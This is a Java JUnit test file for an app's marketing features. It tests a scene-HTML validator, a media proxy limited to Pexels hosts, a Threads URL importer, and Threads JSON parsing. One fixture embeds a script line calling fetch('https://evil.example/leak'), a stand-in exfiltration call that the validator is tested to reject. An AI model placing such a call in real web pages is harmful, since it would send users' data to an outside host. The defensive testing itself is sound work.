package com.example.myapp.features.marketing;

import com.example.myapp.features.generator.FfmpegMediaService;
import com.example.myapp.features.marketing.dto.ThreadPostDto;
import org.junit.jupiter.api.Test;
import org.springframework.http.HttpStatus;
import org.springframework.web.client.RestTemplate;

import java.util.Collections;

import static org.junit.jupiter.api.Assertions.*;
import static org.mockito.Mockito.mock;

class MarketingFeaturesTest {

    @Test
    void styleSceneValidator_rejectsExternalUrlAndRandomAndPassesCleanScene() {
        StyleSceneValidator validator = new StyleSceneValidator();

        String badHtml = """
                <!DOCTYPE html><html><head>
                <script src="/scene-runtime/scene.js"></script>
                </head><body>
                <div id="root" data-width="1080" data-height="1920" data-duration="8"></div>
                <script>
                  fetch("https://evil.example/leak");
                  const r = Math.random();
                  window.VideoScene.define({ duration: 8, fps: 30, render(t) {} });
                </script></body></html>
                """;
        StyleSceneValidator.ValidationResult badRes = validator.validate(badHtml);
        assertFalse(badRes.valid());
        assertTrue(badRes.violations().stream().anyMatch(v -> v.contains("Math.random")));
        assertTrue(badRes.violations().stream().anyMatch(v -> v.contains("fetch()")));
        assertTrue(badRes.violations().stream().anyMatch(v -> v.contains("evil.example")));

        String goodHtml = """
                <!DOCTYPE html><html><head>
                <link rel="stylesheet" href="/scene-runtime/fonts.css" />
                <script src="/scene-runtime/scene.js"></script>
                <script src="/scene-runtime/vendor/gsap.min.js"></script>
                </head><body>
                <div id="root" data-duration="8" data-width="1080" data-height="1920" data-composition-id="main">
                  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"></svg>
                </div>
                <script>
                  var rand = window.VideoScene.rng(42);
                  window.VideoScene.define({ duration: 8, fps: 30, render: function(t) {} });
                </script></body></html>
                """;
        StyleSceneValidator.ValidationResult okRes = validator.validate(goodHtml);
        assertTrue(okRes.valid(), () -> "Expected valid HTML but got: " + okRes.violations());
    }

    @Test
    void marketingMediaProxy_blocksUntrustedNonPexelsHosts() {
        MarketingConfigService cfg = mock(MarketingConfigService.class);
        MarketingMediaService mediaService = new MarketingMediaService(cfg, new RestTemplate());

        assertEquals(HttpStatus.FORBIDDEN, mediaService.proxyAllowedMedia("https://127.0.0.1/test.mp4").getStatusCode());
        assertEquals(HttpStatus.FORBIDDEN, mediaService.proxyAllowedMedia("https://evil.com/video.mp4").getStatusCode());
        assertEquals(HttpStatus.FORBIDDEN, mediaService.proxyAllowedMedia("http://videos.pexels.com/test.mp4").getStatusCode());
        assertTrue(MarketingMediaService.isAllowedProxyHost("videos.pexels.com"));
        assertFalse(MarketingMediaService.isAllowedProxyHost("notpexels.com"));
    }

    @Test
    void threadImportService_rejectsNonThreadsUrls() {
        ThreadImportService threadService = new ThreadImportService(
                new RestTemplate(),
                mock(com.example.myapp.features.generator.JobMediaService.class),
                mock(MarketingConfigService.class),
                mock(WorkspaceRunService.class),
                mock(MarketingLlmHelper.class),
                mock(FfmpegMediaService.class)
        );
        assertThrows(IllegalArgumentException.class, () -> threadService.importPublicThread("https://evil.com/@user/post/1"));
        assertThrows(IllegalArgumentException.class, () -> threadService.importPublicThread("http://localhost:8080/test"));
    }

    @Test
    void parseThreadsHtml_extractsMultilineTextRepostsQuotesSharesAndDirectRepliesIgnoringRelated() {
        ThreadImportService threadService = new ThreadImportService(
                new RestTemplate(),
                mock(com.example.myapp.features.generator.JobMediaService.class),
                mock(MarketingConfigService.class),
                mock(WorkspaceRunService.class),
                mock(MarketingLlmHelper.class),
                mock(FfmpegMediaService.class)
        );

        String sampleHtml = """
                <html><head>
                <meta content="Truncated OG" property="og:description" />
                </head><body>
                <script type="application/json" data-sjs>
                {"require":[["RelayPrefetchedStreamCache","next",[],["adp_BarcelonaPostPageTargetQueryRelayPreloader_1",{"__bbox":{"result":{"data":{"media":{"pk":"1001","user":{"username":"zuck"},"caption":{"text":"Dòng 1: Chia sẻ nhanh\\n\\n- Ý chính 1\\n- Ý chính 2"},"like_count":4291,"text_post_app_info":{"direct_reply_count":443,"repost_count":166,"quote_count":36,"reshare_count":97}}}}}}]]]}
                </script>
                <script type="application/json" data-sjs>
                {"require":[["RelayPrefetchedStreamCache","next",[],["adp_BarcelonaLoggedOutRelatedPostsWWWQueryRelayPreloader_2",{"__bbox":{"result":{"data":{"relatedPosts":{"threads":[{"thread_items":[{"post":{"pk":"9999","user":{"username":"unrelated_spam"},"caption":{"text":"Spam unrelated post"},"like_count":1,"text_post_app_info":{"direct_reply_count":0,"repost_count":0,"quote_count":0}}}]}]}}}}}]]]}
                </script>
                <script type="application/json" data-sjs>
                {"require":[["RelayPrefetchedStreamCache","next",[],["adp_BarcelonaPostPageDownwardQueryRelayPreloader_3",{"__bbox":{"result":{"data":{"media":{"text_post_app_info":{"direct_replies":{"edges":[{"node":{"posts":{"edges":[{"node":{"pk":"2001","user":{"username":"alice_vn"},"caption":{"text":"Quá hay luôn!"},"like_count":52,"text_post_app_info":{"direct_reply_count":3,"repost_count":11,"quote_count":2,"reshare_count":5}}}]}}}]}}}}}}}]]]}
                </script>
                </body></html>
                """;

        ThreadPostDto dto = threadService.parseThreadsHtml(
                sampleHtml,
                "https://www.threads.com/@zuck/post/Dgps-VkkfXs",
                "zuck",
                Collections.emptyList()
        );

        assertEquals("zuck", dto.getPost().getUsername());
        assertEquals("Dòng 1: Chia sẻ nhanh\n\n- Ý chính 1\n- Ý chính 2", dto.getPost().getText());
        assertEquals(4291, dto.getPost().getLikes());
        assertEquals(443, dto.getPost().getRepliesCount());
        assertEquals(166, dto.getPost().getReposts());
        assertEquals(36, dto.getPost().getQuotes());
        assertEquals(97, dto.getPost().getShares());

        assertEquals(1, dto.getReplies().size());
        assertEquals("alice_vn", dto.getReplies().get(0).getUsername());
        assertEquals("Quá hay luôn!", dto.getReplies().get(0).getText());
        assertEquals(52, dto.getReplies().get(0).getLikes());
        assertEquals(11, dto.getReplies().get(0).getReposts());
        assertEquals(2, dto.getReplies().get(0).getQuotes());
        assertEquals(5, dto.getReplies().get(0).getShares());
    }
}
